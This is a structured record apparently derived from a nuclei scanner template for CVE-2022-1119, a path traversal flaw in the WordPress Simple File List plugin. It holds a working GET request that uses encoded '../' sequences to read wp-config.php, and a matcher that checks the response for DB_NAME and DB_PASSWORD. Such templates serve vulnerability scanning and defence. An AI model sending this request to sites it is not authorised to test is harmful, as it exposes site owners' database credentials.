# Slot: bda1d5fcfdca383f
## Domain
security/nuclei/high

## Invariant
WordPress Simple File List <3.2.8 - Local File Inclusion

## Context
tags: cve, cve2022, wp, wp-plugin, wpscan, lfi, wordpress, simplefilelist, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2022/CVE-2022-1119.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/simple-file-list/includes/ee-downloader.php?eeFile=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e/wp-config.php']

## Gate
- word part=body values=['DB_NAME', 'DB_PASSWORD'] cond=and
- status part=body values=[200] cond=or

## Embedding
9eEH8hvt/gLwAhEMCQDz7AQF5/YQBQf78/4A7AXE+u799xv1/fb3DfsP+gb6+ggDCQAS7P0YAPUjA+UOAArFFPoL+/z4CO0LFyAJ9Q/59/P/DPf2BP/6DhP889Yd/+fxIfn3f90K+/ASBvHoAwYV+QLcAd37AwoWBOkbBAQTFwghKP4NAwML+wkKGu/xBufy/C7iCALy7ifmDv0GHfz3EAoA7zX52gQNBvkB+gry+gT7FwQN5gT5EgID7gMJH+nt5OoKDg31D+IiAAIb7fv5+Afl/wkE++MA5hIfE/L095L98AT13vkC4xYS/fTuA/sk3f4PAvXp/QkCLg4N6gocCNoIA/IJCRgEDwHlEe4H/Rb5Bf7/DB3o5vb7/AbyBQEM9g/iKfrvFgz2/hHxAP/2DQgUCfMXDfIVDQLj/PYS8Jb/GQ/4BQzi/f76C/X5+g4FChj4+P5NCPz6BQkFDgYEE/UAEgoGC+vsCNr/8tgBBgIIBAwL9QgTBuP6Ahb7ESDy

## Metadata
- source: marked
- severity: high
